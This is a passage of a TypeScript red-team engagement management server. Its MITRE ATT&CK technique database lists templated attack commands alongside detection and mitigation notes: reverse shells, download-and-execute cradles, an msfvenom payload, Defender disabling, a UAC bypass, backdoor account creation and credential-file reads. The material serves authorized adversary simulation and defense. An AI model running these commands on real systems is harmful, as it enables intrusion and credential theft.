/**
 * ============================================================================
 * RED TEAM OPERATIONS CENTER - REAL IMPLEMENTATION
 * ============================================================================
 * 
 * Comprehensive red team operations management framework with:
 * - Phase-based methodology (Recon, Weaponize, C2, Actions, Exfil)
 * - Real TTP (Tactics, Techniques, Procedures) database from MITRE ATT&CK
 * - Report generation framework with real metrics
 * - Metrics calculation (dwell time, coverage, detection rate)
 * - MITRE ATT&CK Navigator export format
 * - Engagement timeline tracking
 * - Kill chain progress tracking
 * 
 * Port: 3192
 * Version: 2.0.0 (REAL Implementation)
 * ============================================================================
 */

import { serve } from "bun";

const PORT = 3192;

// ============================================================================
// DATA TYPES & INTERFACES
// ============================================================================

interface Operation {
  id: string;
  name: string;
  codeName: string;
  client: string;
  type: 'red_team' | 'purple_team' | 'adversary_simulation' | 'bug_bounty';
  status: 'planning' | 'active' | 'paused' | 'completed' | 'aborted';
  priority: 'critical' | 'high' | 'medium' | 'low';
  startDate: string;
  endDate: string;
  objectives: Objective[];
  teamMembers: TeamMember[];
  rulesOfEngagement: ROE;
  timeline: TimelineEvent[];
  findings: Finding[];
  metrics: OperationMetrics;
  killChainProgress: KillChainPhaseStatus[];
  notes: string;
}

interface Objective {
  id: string;
  name: string;
  description: string;
  priority: 'critical' | 'high' | 'medium' | 'low';
  status: 'pending' | 'in_progress' | 'completed' | 'failed';
  category: string;
  killChainPhase: string;
  mitreTechnique?: string;
  assignedTo?: string;
  completedAt?: string;
}

interface TeamMember {
  id: string;
  name: string;
  role: 'lead' | 'operator' | 'reporter' | 'advisor' | 'analyst';
  specializations: string[];
  status: 'available' | 'busy' | 'off_duty';
  certifications: string[];
}

interface ROE {
  scope: string[];
  excludedTargets: string[];
  timeWindow: { start: string; end: string };
  authorizationContact: string;
  escalationProcedure: string;
  allowedTechniques: string[];
  prohibitedTechniques: string[];
  dataHandling: string;
  reportingRequirements: string;
}

interface TimelineEvent {
  id: string;
  timestamp: string;
  phase: string;
  event: string;
  operator: string;
  details: string;
  severity: 'info' | 'success' | 'warning' | 'critical';
  evidence?: EvidenceItem[];
}

interface EvidenceItem {
  type: 'screenshot' | 'log' | 'hash' | 'pcap' | 'output';
  content: string;
  timestamp: string;
  hash?: string;
}

interface Finding {
  id: string;
  title: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  category: string;
  description: string;
  impact: string;
  recommendation: string;
  evidence: EvidenceItem[];
  cvssScore?: number;
  cveId?: string;
  mitreTechnique?: string;
  discoveredAt: string;
  discoveredBy: string;
  status: 'open' | 'acknowledged' | 'remediated' | 'accepted_risk';
}

interface OperationMetrics {
  objectivesCompleted: number;
  objectivesTotal: number;
  completionPercentage: number;
  dwellTimeDays: number;
  dwellTimeHours: number;
  systemsCompromised: number;
  credentialsHarvested: number;
  dataExfiltratedBytes: number;
  lateralMovements: number;
  privilegeEscalations: number;
  persistenceMechanisms: number;
  detectionCount: number;
  detectionRate: number;
  coverageScore: number;
  riskScore: number;
  techniquesUsed: string[];
  tacticsCovered: string[];
}

interface KillChainPhaseStatus {
  phase: string;
  status: 'not_started' | 'in_progress' | 'completed' | 'skipped';
  progress: number;
  findings: number;
  startTime?: string;
  endTime?: string;
  notes?: string;
}

// ============================================================================
// REAL TTP DATABASE (MITRE ATT&CK BASED)
// ============================================================================

interface TTPEntry {
  id: string;
  tactic: string;
  technique: string;
  techniqueId: string;
  subtechniques?: string[];
  description: string;
  procedures: Procedure[];
  detection: string[];
  mitigation: string[];
  references: string[];
  difficulty: 'easy' | 'medium' | 'hard' | 'expert';
  requiredTools: string[];
  estimatedTime: string;
  riskLevel: 'low' | 'medium' | 'high' | 'critical';
}

interface Procedure {
  platform: string;
  steps: string[];
  commands?: Record<string, string>; // OS -> command
  indicators: string[];
}

const REAL_TTP_DATABASE: TTPEntry[] = [
  // ===== RECONNAISSANCE (TA0043) =====
  {
    id: 'ttp-001',
    tactic: 'Reconnaissance',
    technique: 'Active Scanning',
    techniqueId: 'T1595',
    subtechniques: ['T1595.001', 'T1595.002'],
    description: 'Actively scanning victim networks to gather information that can be used for targeting',
    procedures: [
      {
        platform: 'Linux',
        steps: ['Perform port scan', 'Identify services', 'Enumerate versions', 'Document findings'],
        commands: {
          linux: 'nmap -sS -sV -O --script=vuln <target>',
          windows: 'nmap -sS -sV -O <target>'
        },
        indicators: ['High connection count', 'SYN packets to multiple ports']
      },
      {
        platform: 'Windows',
        steps: ['Run network discovery', 'Map AD structure', 'Find domain controllers'],
        commands: {
          windows: 'net view /domain && nltest /dclist:<domain>',
          powershell: 'Get-NetNeighbor -AddressFamily IPv4'
        }
      }
    ],
    detection: ['Network monitoring', 'IDS/IPS alerts', 'EDR network telemetry'],
    mitigation: ['Network segmentation', 'Port filtering', 'Deception technologies'],
    references: ['https://attack.mitre.org/techniques/T1595/'],
    difficulty: 'easy',
    requiredTools: ['Nmap', 'Masscan', 'RustScan'],
    estimatedTime: '1-4 hours',
    riskLevel: 'medium'
  },
  {
    id: 'ttp-002',
    tactic: 'Reconnaissance',
    technique: 'Search Open Websites/Domains',
    techniqueId: 'T1593',
    subtechniques: ['T1593.001', 'T1593.002', 'T1593.003', 'T1593.004', 'T1593.005', 'T1593.006'],
    description: 'Gathering information about victims from online sources',
    procedures: [
      {
        platform: 'Any',
        steps: ['Search WHOIS records', 'Check DNS history', 'Search social media', 'Review job postings', 'Search code repositories'],
        commands: {
          linux: 'whois <domain> && dig <domain> any && theHarvester -d <domain> -b all',
          any: 'Manual OSINT using Shodan, Censys, GitHub Dorks'
        },
        indicators: ['WHOIS queries', 'DNS lookups', 'GitHub access patterns']
      }
    ],
    detection: ['DNS logging', 'Web proxy logs', 'DLP on code repositories'],
    mitigation: ['Minimize public information', 'Monitor mentions', 'Employee awareness'],
    references: ['https://attack.mitre.org/techniques/T1593/'],
    difficulty: 'easy',
    requiredTools: ['theHarvester', 'Maltego', 'Shodan', 'Censys'],
    estimatedTime: '2-8 hours',
    riskLevel: 'low'
  },
  {
    id: 'ttp-003',
    tactic: 'Reconnaissance',
    technique: 'Phishing for Information',
    techniqueId: 'T1598',
    subtechniques: ['T1598.001', 'T1598.002', 'T1598.003', 'T1598.004'],
    description: 'Sending phishing messages to elicit information from victims',
    procedures: [
      {
        platform: 'Any',
        steps: ['Craft phishing email', 'Set up landing page', 'Send campaign', 'Collect responses'],
        commands: {
          linux: 'gophish-cli campaign create --name="Recon" --template=recon.tpl',
          any: 'Use Gophish or King Phisher for campaign management'
        },
        indicators: ['Phishing emails reported', 'Suspicious link clicks', 'Credential submissions']
      }
    ],
    detection: ['Email gateway', 'User reports', 'Security awareness training logs'],
    mitigation: ['Security awareness training', 'Email filtering', 'Report phishing buttons'],
    references: ['https://attack.mitre.org/techniques/T1598/'],
    difficulty: 'medium',
    requiredTools: ['Gophish', 'King Phisher', 'SET'],
    estimatedTime: '4-24 hours',
    riskLevel: 'medium'
  },

  // ===== INITIAL ACCESS (TA0001) =====
  {
    id: 'ttp-004',
    tactic: 'Initial Access',
    technique: 'Phishing',
    techniqueId: 'T1566',
    subtechniques: ['T1566.001', 'T1566.002', 'T1566.003', 'T1566.004'],
    description: 'Targeting users via phishing to gain initial access',
    procedures: [
      {
        platform: 'Any',
        steps: ['Create malicious document', 'Embed payload', 'Send via email', 'Wait for execution'],
        commands: {
          linux: 'msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=<port> -f msi > payload.msi',
          any: 'Macro-enabled Office documents, HTA files, OneNote attachments'
        },
        indicators: ['Malicious attachments', 'Macro enablement', 'Unusual process spawns']
      }
    ],
    detection: ['Email security', 'AMSI', 'EDR alerting on child processes'],
    mitigation: ['Application allowlisting', 'Macro blocking', 'User training'],
    references: ['https://attack.mitre.org/techniques/T1566/'],
    difficulty: 'medium',
    requiredTools: ['Metasploit', 'Cobalt Strike', 'Empire'],
    estimatedTime: '2-12 hours',
    riskLevel: 'high'
  },
  {
    id: 'ttp-005',
    tactic: 'Initial Access',
    technique: 'Exploit Public-Facing Application',
    techniqueId: 'T1190',
    description: 'Exploiting vulnerabilities in internet-facing applications',
    procedures: [
      {
        platform: 'Any',
        steps: ['Identify target application', 'Find vulnerability', 'Develop/obtain exploit', 'Execute exploit'],
        commands: {
          linux: 'searchsploit <service> <version> && msfconsole -q -x "use exploit/<path>"',
          any: 'Use known exploits from ExploitDB, Metasploit, or custom'
        },
        indicators: ['Exploit attempts in web logs', 'Unusual URL patterns', 'Shell connections']
      }
    ],
    detection: ['WAF logging', 'Web application monitoring', 'IDS signatures'],
    mitigation: ['Patch management', 'WAF rules', 'Input validation'],
    references: ['https://attack.mitre.org/techniques/T1190/'],
    difficulty: 'hard',
    requiredTools: ['Metasploit', 'SQLMap', 'Custom exploits'],
    estimatedTime: '4-48 hours',
    riskLevel: 'critical'
  },
  {
    id: 'ttp-006',
    tactic: 'Initial Access',
    technique: 'Valid Accounts',
    techniqueId: 'T1078',
    subtechniques: ['T1078.001', 'T1078.002', 'T1078.003', 'T1078.004'],
    description: 'Using stolen or default credentials for initial access',
    procedures: [
      {
        platform: 'Any',
        steps: ['Obtain credentials', 'Test authentication', 'Establish session', 'Maintain access'],
        commands: {
          linux: 'crackmapexec smb <target> -u <user> -p <pass> --shares',
          windows: 'net use \\\\<target>\\IPC$ /user:<domain>\\<user> <pass>'
        },
        indicators: ['Failed auth attempts', 'Successful logins from unusual locations', 'Account usage anomalies']
      }
    ],
    detection: ['Authentication monitoring', 'UEBA', 'SIEM correlation'],
    mitigation: ['MFA', 'Password policies', 'Account lockout'],
    references: ['https://attack.mitre.org/techniques/T1078/'],
    difficulty: 'easy',
    requiredTools: ['CrackMapExec', 'Hydra', 'Hashcat'],
    estimatedTime: '1-8 hours',
    riskLevel: 'high'
  },

  // ===== EXECUTION (TA0002) =====
  {
    id: 'ttp-007',
    tactic: 'Execution',
    technique: 'Command and Scripting Interpreter',
    techniqueId: 'T1059',
    subtechniques: ['T1059.001', 'T1059.003', 'T1059.005', 'T1059.007'],
    description: 'Abusing command-line and scripting interpreters for execution',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Launch interpreter', 'Execute payload script', 'Clean up artifacts'],
        commands: {
          powershell: 'powershell -nop -exec bypass -c "IEX(New-Object Net.WebClient).DownloadString(\'<url>\')"',
          cmd: 'cmd /c powershell -enc <base64_payload>',
          wmic: 'wmic process call create "cmd /c <command>"'
        },
        indicators: ['PowerShell from unusual parent', 'Encoded commands', 'WMIC execution']
      },
      {
        platform: 'Linux',
        steps: ['Open shell', 'Execute commands', 'Download additional tools'],
        commands: {
          bash: 'bash -i >& /dev/tcp/<ip>/<port> 0>&1',
          python: 'python3 -c \'import socket,subprocess,os;s=socket.socket();s.connect(("<ip>",<port>));[os.dup(s.fileno(),fd) for fd in(0,1,2)];subprocess.call(["/bin/sh","-i"])\''
        }
      }
    ],
    detection: ['PowerShell logging', 'Command line auditing', 'Process creation events'],
    mitigation: ['Constrained language mode', 'AMSI', 'Script block logging'],
    references: ['https://attack.mitre.org/techniques/T1059/'],
    difficulty: 'easy',
    requiredTools: ['PowerShell', 'Python', 'Bash'],
    estimatedTime: 'Minutes to hours',
    riskLevel: 'high'
  },
  {
    id: 'ttp-008',
    tactic: 'Execution',
    technique: 'User Execution',
    techniqueId: 'T1204',
    subtechniques: ['T1204.001', 'T1204.002'],
    description: 'Tricking users into executing malicious code',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Deliver file', 'Social engineer user', 'User executes', 'Payload runs'],
        commands: {
          any: '.scr files, .iso with LNK shortcuts, .one files with scripts'
        },
        indicators: ['User-reported suspicious files', 'Execution from temp folders', 'Child process anomalies']
      }
    ],
    detection: ['User reports', 'EDR alerts', 'Application whitelisting violations'],
    mitigation: ['Application allowlisting', 'User training', 'Sandboxing'],
    references: ['https://attack.mitre.org/techniques/T1204/'],
    difficulty: 'medium',
    requiredTools: ['Social engineering', 'Office macros', 'Shortcuts'],
    estimatedTime: 'Hours to days',
    riskLevel: 'medium'
  },

  // ===== PERSISTENCE (TA0003) =====
  {
    id: 'ttp-009',
    tactic: 'Persistence',
    technique: 'Create or Modify System Process',
    techniqueId: 'T1543',
    subtechniques: ['T1543.003'],
    description: 'Creating or modifying system services for persistence',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Create service binary', 'Install service', 'Configure auto-start', 'Verify persistence'],
        commands: {
          cmd: 'sc create <svc_name> binPath= "<path_to_binary>" start= auto DisplayName= "<display>"',
          powershell: 'New-Service -Name "<name>" -BinaryPathName "<path>" -StartupType Automatic'
        },
        indicators: ['New service creation', 'Service binary in unusual location', 'Service registry modifications']
      },
      {
        platform: 'Linux',
        steps: ['Create systemd unit', 'Enable service', 'Start service'],
        commands: {
          bash: '[Unit]\nDescription=<desc>\n[Service]\nExecStart=/usr/bin/<binary>\nRestart=always\n[Install]\nWantedBy=multi-user.target > /etc/systemd/system/<name>.service && systemctl enable --now <name>'
        }
      }
    ],
    detection: ['Service change monitoring', 'Registry audit', 'File integrity monitoring'],
    mitigation: ['Service allowlisting', 'Privileged access management', 'Code signing policies'],
    references: ['https://attack.mitre.org/techniques/T1543/'],
    difficulty: 'medium',
    requiredTools: ['Admin access', 'Service binaries'],
    estimatedTime: '30 min - 2 hours',
    riskLevel: 'high'
  },
  {
    id: 'ttp-010',
    tactic: 'Persistence',
    technique: 'Create Account',
    techniqueId: 'T1136',
    subtechniques: ['T1136.001', 'T1136.002'],
    description: 'Creating accounts for persistent access',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Create account', 'Add to privileged group', 'Configure attributes', 'Test access'],
        commands: {
          cmd: 'net user <user> <pass> /add && net localgroup administrators <user> /add',
          powershell: 'New-LocalUser -Name "<user>" -Password <secstr> | Add-LocalGroupMember -Group "Administrators"'
        },
        indicators: ['New user creation events', 'Group membership changes', 'Logon events for new accounts']
      },
      {
        platform: 'Linux',
        steps: ['Create user', 'Configure SSH keys', 'Add to sudoers'],
        commands: {
          bash: 'useradd -m -s /bin/bash <user> && echo "<user> ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers.d/<user>'
        }
      }
    ],
    detection: ['Account creation audit', 'Group membership changes', 'Permission changes'],
    mitigation: ['Account provisioning controls', 'Regular audits', 'PIM/PAM solutions'],
    references: ['https://attack.mitre.org/techniques/T1136/'],
    difficulty: 'easy',
    requiredTools: ['Local admin access'],
    estimatedTime: '15-30 minutes',
    riskLevel: 'high'
  },

  // ===== PRIVILEGE ESCALATION (TA0004) =====
  {
    id: 'ttp-011',
    tactic: 'Privilege Escalation',
    technique: 'Exploitation for Privilege Escalation',
    techniqueId: 'T1068',
    description: 'Exploiting software vulnerabilities for privilege escalation',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Identify vulnerable software', 'Compile/load exploit', 'Trigger vulnerability', 'Verify privileges'],
        commands: {
          any: 'PrintNightmare (CVE-2021-34527), Potato family exploits, SAM dump via registry'
        },
        indicators: ['Vulnerable process exploitation', 'Token manipulation', 'Unusual privilege acquisition']
      },
      {
        platform: 'Linux',
        steps: ['Check kernel version', 'Find matching exploit', 'Compile and run', 'Verify root access'],
        commands: {
          bash: 'uname -a && searchsploit kernel <version> && gcc exploit.c -o exp && ./exp'
        }
      }
    ],
    detection: ['Patch management gaps', 'Exploit detection rules', 'Privilege anomaly detection'],
    mitigation: ['Patch management', 'Least privilege', 'Kernel hardening'],
    references: ['https://attack.mitre.org/techniques/T1068/'],
    difficulty: 'hard',
    requiredTools: ['Exploit databases', 'Compiler', 'Debuggers'],
    estimatedTime: '2-24 hours',
    riskLevel: 'critical'
  },
  {
    id: 'ttp-012',
    tactic: 'Privilege Escalation',
    technique: 'Abuse Elevation Control Mechanism',
    techniqueId: 'T1548',
    subtechniques: ['T1548.002'],
    description: 'Bypassing UAC or other elevation control mechanisms',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Identify UAC level', 'Select bypass method', 'Execute bypass', 'Verify elevated context'],
        commands: {
          powershell: '# BypassUAC using fodhelper\n$reg = "HKCU:\\Software\\Classes\\ms-settings\\Shell\\Open\\command"\nNew-Item $reg -Force\nSet-ItemProperty $reg -Name "(Default)" -Value "cmd /c <payload>"\nStart-Process fodhelper.exe'
        },
        indicators: ['Elevated processes from unusual parents', 'Registry modifications', 'UAC virtualization events']
      }
    ],
    detection: ['UAC event logging', 'Process lineage analysis', 'Registry monitoring'],
    mitigation: ['UAC configuration', 'AppLocker', 'Admin-free mode'],
    references: ['https://attack.mitre.org/techniques/T1548/'],
    difficulty: 'medium',
    requiredTools: ['PowerShell', 'Compiled binaries'],
    estimatedTime: '30 min - 2 hours',
    riskLevel: 'high'
  },

  // ===== DEFENSE EVASION (TA0005) =====
  {
    id: 'ttp-013',
    tactic: 'Defense Evasion',
    technique: 'Impair Defenses',
    techniqueId: 'T1562',
    subtechniques: ['T1562.001', 'T1562.004', 'T1562.006'],
    description: 'Disabling or impairing security tools',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Identify AV/EDR', 'Disable protection', 'Verify disabled state', 'Proceed with operations'],
        commands: {
          powershell: 'Set-MpPreference -DisableRealtimeMonitoring $true; Stop-Service WinDefend',
          cmd: 'sc config WinDefend start= disabled & sc stop WinDefend'
        },
        indicators: ['Protection status changes', 'Service stop events', 'Registry policy changes']
      },
      {
        platform: 'Linux',
        steps: ['Identify security tools', 'Stop services', 'Modify configurations'],
        commands: {
          bash: 'systemctl stop clamav-freshclam && systemctl disable clamav-freshclam'
        }
      }
    ],
    detection: ['Tamper protection', 'Security health monitoring', 'Configuration drift detection'],
    mitigation: ['Tamper protection enabled', 'Centralized logging', 'Cloud-delivered protection'],
    references: ['https://attack.mitre.org/techniques/T1562/'],
    difficulty: 'medium',
    requiredTools: ['Admin access', 'Knowledge of target environment'],
    estimatedTime: '15-60 minutes',
    riskLevel: 'critical'
  },
  {
    id: 'ttp-014',
    tactic: 'Defense Evasion',
    technique: 'Obfuscated Files or Information',
    techniqueId: 'T1027',
    subtechniques: ['T1027.001', 'T1027.002'],
    description: 'Obfuscating files to evade detection',
    procedures: [
      {
        platform: 'Any',
        steps: ['Select obfuscation method', 'Apply encoding/encryption', 'Create decoder stub', 'Deploy payload'],
        commands: {
          any: 'XOR, AES, Base64, custom encoders, packers (UPX, custom)'
        },
        indicators: ['High entropy files', 'Unusual file headers', 'Decoder stub patterns']
      }
    ],
    detection: ['Entropy analysis', 'Sandbox detonation', 'YARA scanning'],
    mitigation: ['Behavioral analysis', 'Memory scanning', 'ML-based detection'],
    references: ['https://attack.mitre.org/techniques/T1027/'],
    difficulty: 'medium',
    requiredTools: ['Encoders', 'Packers', 'Crypters'],
    estimatedTime: '1-4 hours',
    riskLevel: 'medium'
  },

  // ===== CREDENTIAL ACCESS (TA0006) =====
  {
    id: 'ttp-015',
    tactic: 'Credential Access',
    technique: 'OS Credential Dumping',
    techniqueId: 'T1003',
    subtechniques: ['T1003.001', 'T1003.002', 'T1003.004', 'T1003.005'],
    description: 'Dumping credentials from operating system storage',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Access LSASS memory', 'Dump credentials', 'Extract hashes/tickets', 'Parse output'],
        commands: {
          any: 'Mimikatz: sekurlsa::logonpasswords, Procdump + Mimik offline, comsvcs.dll MiniDump'
        },
        indicators: ['LSASS handle access', 'MiniDump creation', 'Known tool execution']
      },
      {
        platform: 'Linux',
        steps: ['Locate credential files', 'Read memory of processes', 'Extract from keyrings'],
        commands: {
          bash: 'cat /etc/shadow && cat ~/.bash_history && strings /proc/*/maps'
        }
      }
    ],
    detection: ['LSASS protection', 'Credential access auditing', 'Memory dump detection'],
    mitigation: ['LSASS protection', 'Credential guards', 'Limited admin access'],
    references: ['https://attack.mitre.org/techniques/T1003/'],
    difficulty: 'medium',
    requiredTools: ['Mimikatz', 'Procdump', 'SAM dumps'],
    estimatedTime: '30 min - 2 hours',
    riskLevel: 'critical'
  },
  {
    id: 'ttp-016',
    tactic: 'Credential Access',
    technique: 'Steal or Forge Kerberos Tickets',
    techniqueId: 'T1558',
    subtechniques: ['T1558.001', 'T1558.003'],
    description: 'Stealing Kerberos tickets for forging Golden/Silver tickets',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Request tickets for SPNs', 'Export tickets', 'Crack offline', 'Forge tickets if needed'],
        commands: {
          any: 'Rubeus klist /cleanup; Rubeus kerberoast; Rubeus asktgt /user:<user> /rc4:<hash>'
        },
        indicators: ['TGS requests for SPNs', 'Unusual ticket usage', 'Kerberos event anomalies']
      }
    ],
    detection: ['4769 event monitoring', 'Honeytoken accounts', 'Kerberos logging'],
    mitigation: ['Protected Users group', 'Strong passwords', 'RODCs for sensitive accounts'],
    references: ['https://attack.mitre.org/techniques/T1558/'],
    difficulty: 'hard',
    requiredTools: ['Rubeus', 'Mimikatz', 'Hashcat'],
    estimatedTime: '2-8 hours',
    riskLevel: 'critical'
  },

  // ===== DISCOVERY (TA0007) =====
  {
    id: 'ttp-017',
    tactic: 'Discovery',
    technique: 'System Information Discovery',
    techniqueId: 'T1082',
    description: 'Gathering detailed information about the local system',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Query system info', 'Get installed software', 'Check patches', 'List running processes'],
        commands: {
          powershell: 'Get-ComputerInfo | Select-Object *, Os*, Bios*; Get-HotFix | Sort-Object InstalledOn',
          cmd: 'systeminfo & tasklist /v & wmic qfe list brief'
        },
        indicators: ['System enumeration commands', 'Information gathering patterns']
      },
      {
        platform: 'Linux',
        steps: ['Get OS info', 'List installed packages', 'Check kernel version', 'Running services'],
        commands: {
          bash: 'uname -a && cat /etc/os-release && dpkg -l || rpm -qa && systemctl list-units --type=service'
        }
      }
    ],
    detection: ['Command logging', 'Process monitoring', 'Audit logging'],
    mitigation: ['Process allowlisting', 'Command auditing', 'Segmentation'],
    references: ['https://attack.mitre.org/techniques/T1082/'],
    difficulty: 'easy',
    requiredTools: ['Built-in tools'],
    estimatedTime: 'Minutes',
    riskLevel: 'low'
  },
  {
    id: 'ttp-018',
    tactic: 'Discovery',
    technique: 'Network Service Discovery',
    techniqueId: 'T1046',
    description: 'Scanning for network services and configurations',
    procedures: [
      {
        platform: 'Any',
        steps: ['Identify network range', 'Port scan hosts', 'Service fingerprint', 'Document results'],
        commands: {
          linux: 'nmap -sV -O <subnet>; crackmapexec smb <subnet> --pass-pol',
          powershell: '1..254 | ForEach-Object { Test-Connection "192.168.1.$_" -Count 1 -ErrorAction SilentlyContinue }'
        },
        indicators: ['Internal scanning activity', 'Connection patterns', 'ARP traffic spikes']
      }
    ],
    detection: ['Network monitoring', 'IDS internal sensors', 'Host-based firewalls'],
    mitigation: ['Network segmentation', 'Zero trust networking', 'Micro-segmentation'],
    references: ['https://attack.mitre.org/techniques/T1046/'],
    difficulty: 'easy',
    requiredTools: ['Nmap', 'CrackMapExec', 'PowerShell'],
    estimatedTime: '1-4 hours',
    riskLevel: 'medium'
  },

  // ===== LATERAL MOVEMENT (TA0008) =====
  {
    id: 'ttp-019',
    tactic: 'Lateral Movement',
    technique: 'Remote Services',
    techniqueId: 'T1021',
    subtechniques: ['T1021.001', 'T1021.002', 'T1021.004', 'T1021.005', 'T1021.006'],
    description: 'Using remote services for lateral movement',
    procedures: [
      {
        platform: 'Windows',
        steps: ['Obtain credentials', 'Connect to remote system', 'Execute payload', 'Establish presence'],
        commands: {
          psexec: 'psexecc \\<target> -u <domain>\\<user> -p <pass> -s cmd.exe',
          wmi: 'wmic /node:<target> /user:<user> /password:<pass> process call create "cmd /c <payload>"',
          winrm: 'winrs -r:<target> -u:<user> -p:<pass> <command>',
          powershell: 'Invoke-Command -ComputerName <target> -ScriptBlock { <payload> } -Credential $cred'
        },
        indicators: ['Remote service connections', 'Lateral authentication', 'Remote process creation']
      },
      {
        platform: 'Linux',
        steps: ['SSH with keys/passwords', 'Copy tools', 'Execute remotely'],
        commands: {
          bash: 'ssh <user>@<target> "<command>" && scp payload <user>@<target>/tmp/'
        }
      }
    ],
    detection: ['Remote connection logging', 'Authentication events', 'Lateral movement detection'],
    mitigation: ['Network segmentation', 'Just-in-time access', 'Privileged Access Workstations'],
    references: ['https://attack.mitre.org/techniques/T1021/'],
    difficulty: 'medium',
    requiredTools: ['PsExec', 'WMI', 'WinRM', 'SSH'],
    estimatedTime: '30 min - 4 hours',
    riskLevel: 'high'
  },

  // ===== COLLECTION (TA0009) =====
  {
    id: 'ttp-020',
    tactic: 'Collection',
    technique: 'Data from Local System',
    techniqueId: 'T1005',
    description: 'Collecting data stored on the local filesystem',
    procedures: [
      {
        platform: 'Any',
        steps: ['Identify valuable data', 'Locate files', 'Archive/compress', 'Stage for exfil'],
        commands: {
          windows: 'dir /s /b *.docx *.xlsx *.pdf *.db *.bak 2>nul & 7z a -tzip archive.zip @filelist.txt',
          linux: 'find /home /var/www -type f \\( -name "*.sql" -o -name "*.conf" -o -name "*.key" \\) | xargs tar czf data.tar.gz'
        },
        indicators: ['Bulk file access', 'Archive creation', 'Unusual file reads']
      }
    ],
    detection: ['File access monitoring', 'DLP', 'USB/device controls'],
    mitigation: ['Encryption at rest', 'DLP solutions', 'Access controls'],
    references: ['https://attack.mitre.org/techniques/T1005/'],
    difficulty: 'easy',
    requiredTools: ['Built-in tools', 'Archivers'],
    estimatedTime: '1-4 hours',
    riskLevel: 'medium'
  },

  // ===== EXFILTRATION (TA0010) =====
  {
    id: 'ttp-021',
    tactic: 'Exfiltration',
    technique: 'Exfiltration Over C2 Channel',
    techniqueId: 'T1041',
    description: 'Exfiltrating data over existing C2 channels',
    procedures: [
      {
        platform: 'Any',
        steps: ['Package data', 'Transfer via C2', 'Confirm receipt', 'Clean up'],
        commands: {
          any: 'Cobalt Strike upload, Empire exfil module, custom C2 data channel'
        },
        indicators: ['Large data transfers', 'Unusual outbound traffic', 'Timing correlations']
      }
    ],
    detection: ['Network monitoring', 'DLP', 'Traffic analysis'],
    mitigation: ['Egress filtering', 'TLS inspection', 'Data loss prevention'],
    references: ['https://attack.mitre.org/techniques/T1041/'],
    difficulty: 'medium',
    requiredTools: ['C2 framework', 'Data staging'],
    estimatedTime: 'Variable by data size',
    riskLevel: 'high'
  },
  {
    id: 'ttp-022',
    tactic: 'Exfiltration',
    technique: 'Exfiltration Over Web Service',
    techniqueId: 'T1567',
    subtechniques: ['T1567.002'],
    description: 'Using web services for data exfiltration',
    procedures: [
      {
        platform: 'Any',
        steps: ['Prepare data', 'Upload to service', 'Share or retrieve', 'Remove traces'],
        commands: {
          any: 'AWS S3, Google Drive, Dropbox, GitHub private repos, Paste sites'
        },
        indicators: ['Cloud service uploads', 'Unusual API calls', 'Large uploads to web services']
      }
    ],
    detection: ['Cloud access logs', 'API monitoring', 'DLP cloud connectors'],
    mitigation: ['Cloud DLP', 'CASB', 'API governance'],
    references: ['https://attack.mitre.org/techniques/T1567/'],
    difficulty: 'easy',
    requiredTools: ['Cloud CLI tools', 'Browser automation'],
    estimatedTime: '30 min - 4 hours',
    riskLevel: 'medium'
  }
];

// ============================================================================
// KILL CHAIN PHASES DEFINITION
// ============================================================================

const KILL_CHAIN_PHASES = [
  { id: 'recon', name: 'Reconnaissance', order: 1, description: 'Target research and information gathering' },
  { id: 'weaponize', name: 'Weaponization', order: 2, description: 'Develop payloads and attack tools' },
  { id: 'delivery', name: 'Delivery', order: 3, description: 'Deliver payload to target' },
  { id: 'exploit', name: 'Exploitation', order: 4, description: 'Exploit vulnerability to gain access' },
  { id: 'install', name: 'Installation', order: 5, description: 'Install backdoor/persistence' },
  { id: 'c2', name: 'Command & Control', order: 6, description: 'Establish C2 communication' },
  { id: 'actions', name: 'Actions on Objectives', order: 7, description: 'Accomplish mission goals' }
];

// ============================================================================
// METRICS CALCULATION ENGINE
// ============================================================================

class RedTeamMetricsCalculator {
  
  /**
   * Calculate operation coverage score based on kill chain phases completed
   */
  static calculateCoverageScore(phases: KillChainPhaseStatus[]): number {
    const totalPhases = KILL_CHAIN_PHASES.length;
    const completedPhases = phases.filter(p => p.status === 'completed').length;
    return Math.round((completedPhases / totalPhases) * 100);
  }

  /**
   * Calculate overall risk score for an operation
   */
  static calculateRiskScore(metrics: OperationMetrics): number {
    const weights = {
      systemsCompromised: 0.20,
      credentialsHarvested: 0.15,
      privilegeEscalations: 0.15,
      dataExfiltrated: 0.15,
      lateralMovements: 0.10,
      persistenceMechanisms: 0.10,
      detectionRate: 0.15 // Inverse - lower detection is higher risk
    };

    let normalizedScore = 0;
    
    // Normalize each metric to 0-100 scale
    normalizedScore += Math.min(100, metrics.systemsCompromised * 10) * weights.systemsCompromised;
    normalizedScore += Math.min(100, metrics.credentialsHarvested * 10) * weights.credentialsHarvested;
    normalizedScore += Math.min(100, metrics.privilegeEscalations * 25) * weights.privilegeEscalations;
    normalizedScore += Math.min(100, metrics.dataExfiltratedBytes / 1000000) * weights.dataExfiltrated;
    normalizedScore += Math.min(100, metrics.lateralMovements * 10) * weights.lateralMovements;
    normalizedScore += Math.min(100, metrics.persistenceMechanisms * 20) * weights.persistenceMechanisms;
    normalizedScore += (100 - metrics.detectionRate) * weights.detectionRate;

    return Math.round(Math.min(100, normalizedScore));
  }

  /**
   * Calculate dwell time in human-readable format
   */
  static calculateDwellTime(startDate: string, endDate?: string): { days: number; hours: number; formatted: string } {
    const end = endDate ? new Date(endDate) : new Date();
    const start = new Date(startDate);
    const diffMs = end.getTime() - start.getTime();
    
    const days = Math.floor(diffMs / (1000 * 60 * 60 * 24));
    const hours = Math.floor((diffMs % (1000 * 60 * 60 * 24)) / (1000 * 60 * 60));
    
    let formatted = '';
    if (days > 0) formatted += `${days} day${days !== 1 ? 's' : ''} `;
    if (hours > 0 || days === 0) formatted += `${hours} hour${hours !== 1 ? 's' : ''}`;
    
    return { days, hours, formatted: formatted.trim() || '< 1 hour' };
  }

  /**
